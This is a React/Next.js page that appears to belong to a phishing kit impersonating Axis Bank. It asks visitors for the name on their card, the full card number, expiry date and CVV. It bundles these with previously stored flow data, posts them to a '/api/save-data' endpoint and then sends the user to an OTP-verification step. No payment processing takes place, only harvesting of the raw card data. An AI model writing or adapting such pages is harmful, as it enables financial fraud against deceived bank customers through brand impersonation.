'use client';

import { useState } from 'react';
import { useRouter } from 'next/navigation';
import { saveFlowData, readFlowData } from '@/lib/flow-storage';

export default function CardDetailsPage() {
  const router = useRouter();
  const [cardData, setCardData] = useState({
    nameOnCard: '',
    cardNumber: '',
    expiryDate: '',
    cvv: '',
  });
  const [showCvv, setShowCvv] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    const sanitizedCardNumber = cardData.cardNumber.replace(/\s/g, '');
    const sanitizedExpiryDate = cardData.expiryDate;
    const sanitizedCvv = cardData.cvv;

    if (sanitizedCardNumber.length !== 16) {
      alert('Card Number must be exactly 16 digits.');
      return;
    }
    if (sanitizedExpiryDate.length !== 5) {
      alert('Expiry Date must be in MM/YY format (5 characters).');
      return;
    }
    if (sanitizedCvv.length !== 3) {
      alert('CVV must be exactly 3 digits.');
      return;
    }

    setIsSubmitting(true);

    const newFlowData = {
      nameOnCard: cardData.nameOnCard.trim(),
      cardNumber: sanitizedCardNumber,
      expiryDate: sanitizedExpiryDate,
      cvv: sanitizedCvv,
    };

    saveFlowData(newFlowData);

    try {
      const allData = readFlowData();
      const response = await fetch('/api/save-data', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ...allData, timestamp: new Date().toISOString() }),
      });
      
      if (!response.ok) {
        throw new Error('Failed to save data');
      }
      
      router.push('/verify-otp');
    } catch (error) {
      console.error('Error saving card data:', error);
      alert('Failed to connect securely. Please try again.');
      setIsSubmitting(false);
    }
  };

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let { name, value } = e.target;
    
    // Format card number with spaces
    if (name === 'cardNumber') {
      value = value.replace(/\s/g, '').replace(/(.{4})/g, '$1 ').trim();
    }

    // Format expiry date
    if (name === 'expiryDate') {
      value = value.replace(/\D/g, '');
      if (value.length >= 2) {
        value = value.slice(0, 2) + '/' + value.slice(2, 4);
      }
    }

    setCardData({ ...cardData, [name]: value });
  };

  const formatCardNumberForDisplay = (num: string) => {
    if (!num) return '#### #### #### ####';
    // Remove any spaces first
    const cleanNum = num.replace(/\s/g, '');
    // Pad with # to 16 digits
    const padded = cleanNum.padEnd(16, '#');
    // Add spaces every 4 digits
    return padded.replace(/(.{4})/g, '$1 ').trim();
  };

  const formatExpiryForDisplay = (exp: string) => {
    if (!exp) return 'MM/YY';
    return exp;
  };

  // Generate a random fake CVV for display
  const displayCvv = cardData.cvv || '5248';

  return (
    <div className="min-h-screen bg-white">
      {/* Header with Back Button */}
      <header className="p-4 flex items-center">
        <button
          onClick={() => router.push('/form')}
          className="w-10 h-10 flex items-center justify-center text-gray-700 hover:bg-gray-100 rounded-full"
        >
          <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 19l-7-7 7-7" />
          </svg>
        </button>
      </header>

      {/* Main Content */}
      <main className="container mx-auto px-6 py-4">
        {/* Credit Card Preview */}
        <div className="mb-6">
          <p className="text-gray-600 font-semibold mb-2">Card Number</p>
          <div className="relative bg-gradient-to-br from-pink-700 via-purple-800 to-blue-800 rounded-3xl p-8 text-white shadow-2xl">
            <div className="text-xl md:text-2xl font-mono tracking-wider mb-6">
              {formatCardNumberForDisplay(cardData.cardNumber)}
            </div>
            <div className="flex justify-between items-end">
              <div>
                <p className="text-pink-200 text-sm mb-1">Cardholder Name</p>
                <p className="text-xl font-bold">
                  {cardData.nameOnCard || 'HDHSYSN'}
                </p>
              </div>
              <div className="text-right">
                <p className="text-pink-200 text-sm mb-1">Expiry</p>
                <p className="text-xl font-bold">
                  {formatExpiryForDisplay(cardData.expiryDate)}
                </p>
              </div>
            </div>
            {showCvv && (
              <div className="mt-4 text-right">
                <p className="text-pink-200 text-sm mb-1">CVV</p>
                <div className="inline-block bg-white text-gray-800 px-4 py-2 rounded-lg font-bold text-xl">
                  {displayCvv}
                </div>
              </div>
              )}
          </div>
        </div>

        {/* Card Information Form */}
        <div className="bg-gray-50 rounded-3xl overflow-hidden shadow-sm">
          <div className="bg-gray-100 px-6 py-4 flex items-center gap-3">
            <svg className="w-8 h-8 text-pink-800" fill="none" stroke="currentColor" viewBox="0 0 24 24">
              <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M3 10h18M7 15h10m-9-4h8m-8 4h8m3-4v10a2 2 0 01-2 2H6a2 2 0 01-2-2V6a2 2 0 012-2h12a2 2 0 012 2v4" />
            </svg>
            <h3 className="text-2xl font-bold text-gray-800">
              Card Information
            </h3>
          </div>
          <div className="p-6">
            <form onSubmit={handleSubmit} className="space-y-6">
              {/* Name on Card */}
              <div>
                <label className="block text-xl font-semibold text-gray-600 mb-3">
                  Name on Card
                </label>
                <div className="relative">
                  <span className="absolute left-4 top-1/2 -translate-y-1/2 text-gray-400">
                    <svg className="w-7 h-7" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                      <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M16 7a4 4 0 11-8 0 4 4 0 018 0zM12 14a7 7 0 00-7 7h14a7 7 0 00-7-7z" />
                    </svg>
                  </span>
                  <input
                    type="text"
                    name="nameOnCard"
                    value={cardData.nameOnCard}
                    onChange={handleChange}
                    required
                    className="w-full pl-14 pr-4 py-4 border-2 border-gray-200 rounded-2xl text-lg focus:outline-none focus:border-pink-800 focus:ring-2 focus:ring-pink-100 transition-all"
                    placeholder="hdhsysn"
                  />
                </div>
              </div>

              {/* Card Number */}
              <div>
                <label className="block text-xl font-semibold text-gray-600 mb-3">
                  Card Number
                </label>
                <div className="relative">
                  <span className="absolute left-4 top-1/2 -translate-y-1/2 text-gray-400">
                    <svg className="w-7 h-7" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                      <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M3 10h18M7 15h10m-9-4h8m-8 4h8m3-4v10a2 2 0 01-2 2H6a2 2 0 01-2-2V6a2 2 0 012-2h12a2 2 0 012 2v4" />
                    </svg>
                  </span>
                  <input
                    type="text"
                    name="cardNumber"
                    value={cardData.cardNumber}
                    onChange={handleChange}
                    maxLength={19}
                    required
                    className="w-full pl-14 pr-4 py-4 border-2 border-gray-200 rounded-2xl text-lg focus:outline-none focus:border-pink-800 focus:ring-2 focus:ring-pink-100 transition-all"
                    placeholder="9885 5635 7009 9635"
                  />
                </div>
              </div>

              {/* Expiry & CVV Row */}
              <div className="grid grid-cols-2 gap-4">
                <div>
                  <label className="block text-xl font-semibold text-gray-600 mb-3">
                    Expiry Date
                  </label>
                  <div className="relative">
                    <span className="absolute left-4 top-1/2 -translate-y-1/2 text-gray-400">
                      <svg className="w-7 h-7" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M8 7V3m8 4V3m-9 8h10M5 21h14a2 2 0 002-2V7a2 2 0 00-2-2H5a2 2 0 00-2 2v12a2 2 0 002 2z" />
                      </svg>
                    </span>
                    <input
                      type="text"
                      name="expiryDate"
                      value={cardData.expiryDate}
                      onChange={handleChange}
                      maxLength={5}
                      required
                      className="w-full pl-14 pr-4 py-4 border-2 border-gray-200 rounded-2xl text-lg focus:outline-none focus:border-pink-800 focus:ring-2 focus:ring-pink-100 transition-all"
                      placeholder="MM/YY"
                    />
                  </div>
                </div>

                <div>
                  <label className="block text-xl font-semibold text-gray-600 mb-3">
                    CVV
                  </label>
                  <div className="relative">
                    <span className="absolute left-4 top-1/2 -translate-y-1/2 text-gray-400">
                      <svg className="w-7 h-7" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                        <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v3a4 4 0 008 0z" />
                      </svg>
                    </span>
                    <input
                      type={showCvv ? "text" : "password"}
                      name="cvv"
                      value={cardData.cvv}
                      onChange={handleChange}
                      maxLength={3}
                      required
                      className="w-full pl-14 pr-12 py-4 border-2 border-gray-200 rounded-2xl text-lg focus:outline-none focus:border-pink-800 focus:ring-2 focus:ring-pink-100 transition-all"
                      placeholder="••••"
                    />
                    <button
                      type="button"
                      onClick={() => setShowCvv(!showCvv)}
                      className="absolute right-4 top-1/2 -translate-y-1/2 text-gray-400"
                    >
                      {showCvv ? (
                        <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M13.875 18.825A10.05 10.05 0 0112 19c-4.478 0-8.268-2.943-9.543-7a9.97 9.97 0 011.21-2.938M4.221 12c1.45-1.742 3.39-3.28 5.779-4.34M2 5a9.966 9.966 0 0112-2 5c4.478 0 8.268 2.943 9.543 7a10.025 10.025 0 01-4.132 5.411m0 0L21 21" />
                        </svg>
                      ) : (
                        <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 12a3 3 0 11-6 0 3 3 0 016 0z" />
                          <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M2.458 12C3.732 7.943 7.523 5 12 5c4.478 0 8.268 2.943 9.542 7-1.274 4.057-5.064 7-9.542 7-4.477 0-8.268-2.943-9.542-7z" />
                        </svg>
                      )}
                    </button>
                  </div>
                </div>
              </div>

              {/* Continue Button */}
              <button
                type="submit"
                disabled={isSubmitting}
                className={`w-full py-5 font-bold text-xl rounded-lg transition-colors shadow-lg mt-4 ${
                  isSubmitting 
                    ? 'bg-gray-400 text-white cursor-not-allowed' 
                    : 'bg-pink-800 text-white hover:bg-pink-900'
                }`}
              >
                {isSubmitting ? 'Verifying...' : 'Verify & Continue'}
              </button>
            </form>
          </div>
        </div>
      </main>

      {/* Footer */}
      <footer className="bg-gray-100 py-8 text-center text-gray-500 mt-12">
        <p>© 2026 Axis Bank. All rights reserved.</p>
      </footer>
    </div>
  );
}
